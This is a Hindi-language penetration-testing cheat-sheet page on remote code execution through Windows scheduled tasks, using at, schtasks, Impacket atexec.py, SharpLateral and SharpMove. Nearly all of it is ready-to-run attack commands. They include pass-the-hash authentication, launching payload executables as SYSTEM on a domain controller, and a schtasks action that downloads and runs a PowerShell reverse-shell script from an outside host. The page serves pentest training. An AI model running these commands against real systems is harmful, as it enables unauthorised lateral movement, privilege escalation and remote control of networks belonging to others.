# AtExec / SchtasksExec

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="how-it-works"></span>यह कैसे काम करता है

Windows होस्ट पर प्रशासनिक पहुँच के साथ, ऑपरेटर दूरस्थ रूप से शेड्यूल किया गया टास्क बना और शुरू कर सकता है। `/S` विकल्प दूरस्थ होस्ट चुनता है, `/U` और `/P` आवश्यकता पड़ने पर टास्क बनाने के लिए क्रेडेंशियल देते हैं, और `/RU` वह खाता चुनता है जिसके तहत टास्क चलता है। `/TR` द्वारा संदर्भित कमांड दूरस्थ सिस्टम पर मौजूद होना चाहिए।<sup>[[1]](#references)</sup>

पुराना `at` कमांड भी दूरस्थ होस्ट पर कमांड शेड्यूल कर सकता है, जब Schedule सेवा चल रही हो। यह शेड्यूल किए गए जॉब सेवा खाते के तहत चलाता है, जो आमतौर पर `SYSTEM` होता है:<sup>[[5]](#references)</sup>

```cmd
at \\victim 23:00 shutdown -r
```

टास्क बनाएँ और फिर उसे शुरू करें:

```bash
schtasks /create /S <VICTIM> /TN <TASK_NAME> /TR C:\path\executable.exe /SC ONCE /ST 23:00 /RU SYSTEM
schtasks /run /S <VICTIM> /TN <TASK_NAME>
```

उदाहरण के लिए:

```bash
schtasks /create /S dcorp-dc.domain.local /SC ONCE /ST 23:00 /RU SYSTEM /TN MyNewTask /TR C:\Windows\Temp\payload.exe
schtasks /run /S dcorp-dc.domain.local /TN MyNewTask
```

हर सप्ताह दोहराए जाने वाले टास्क के लिए, मान्य साप्ताहिक शेड्यूल का उपयोग करें और दिन स्पष्ट रूप से निर्दिष्ट करें:

```cmd
schtasks /create /S dcorp-dc.domain.local /SC WEEKLY /D MON /ST 23:00 /RU SYSTEM /TN MyWeeklyTask /TR C:\Windows\Temp\payload.exe
schtasks /run /S dcorp-dc.domain.local /TN MyWeeklyTask
```

टास्क की कार्रवाई PowerShell को सीधे भी चला सकती है। नीचे दिया गया लैब उदाहरण एक स्क्रिप्ट डाउनलोड करके चलाता है; पेलोड को केवल आकलन के लिए अधिकृत इन्फ्रास्ट्रक्चर पर होस्ट करें:

```cmd
schtasks /create /S dcorp-dc.domain.local /SC ONCE /ST 23:00 /RU SYSTEM /TN MyNewTask /TR "powershell.exe -NoProfile -Command \"IEX (New-Object Net.WebClient).DownloadString('http://192.0.2.10/InvokePowerShellTcp.ps1')\""
schtasks /run /S dcorp-dc.domain.local /TN MyNewTask
```

Impacket का `atexec.py` Task Scheduler सेवा के माध्यम से दूरस्थ कमांड निष्पादन को स्वचालित करता है और पासवर्ड, NTLM-हैश या Kerberos प्रमाणीकरण स्वीकार करता है।<sup>[[2]](#references)</sup>

```bash
atexec.py 'DOMAIN'/'USER':'PASSWORD'@'target_ip' whoami
```

### <span class="translation-source-anchor" id="impacket-atexec-via-smb"></span>SMB के ज़रिए Impacket `atexec`

Task Scheduler के ज़रिए कमांड चलाएँ (SMB के माध्यम से _\pipe\atsvc_ का उपयोग करके)।\
**kali** में यह /usr/share/doc/python3-impacket/examples/ पर स्थित है

```bash
./atexec.py [[domain/]username[:password]@]<targetName or address> "command"
./atexec.py -hashes <LM:NT> administrator@10.10.10.175 "whoami"
```

### <span class="translation-source-anchor" id="sharplateral-and-sharpmove"></span>SharpLateral और SharpMove

SharpLateral शेड्यूल किए गए टास्क के निष्पादन का एक तरीका प्रदान करता है:<sup>[[3]](#references)</sup>

```bash
SharpLateral schedule HOSTNAME C:\Users\Administrator\Desktop\malware.exe TaskName
```

SharpMove Task Scheduler का एक अन्य कार्यान्वयन प्रदान करता है:<sup>[[4]](#references)</sup>

```bash
SharpMove.exe action=taskscheduler computername=remote.host.local command="C:\windows\temp\payload.exe" taskname=Debug amsi=true username=domain\\user password=password
```

[**सिल्वर टिकट के साथ schtasks का उपयोग**](../active-directory-methodology/silver-ticket.md#host) करने के बारे में अधिक जानकारी यहाँ है।

उपयोग के बाद परीक्षण टास्क हटाएँ:

```bash
schtasks /delete /S <VICTIM> /TN <TASK_NAME> /F
```

## <span class="translation-source-anchor" id="references"></span>संदर्भ

- [1] [Microsoft Learn - schtasks बनाएँ](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/schtasks-create)
- [2] [Fortra Impacket - atexec.py](https://github.com/fortra/impacket/blob/master/examples/atexec.py)
- [3] [SharpLateral](https://github.com/mertdas/SharpLateral)
- [4] [SharpMove](https://github.com/0xthirteen/SharpMove)
- [5] [Microsoft Learn - `at` कमांड](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/at)

{{#include ../../banners/hacktricks-training.md}}
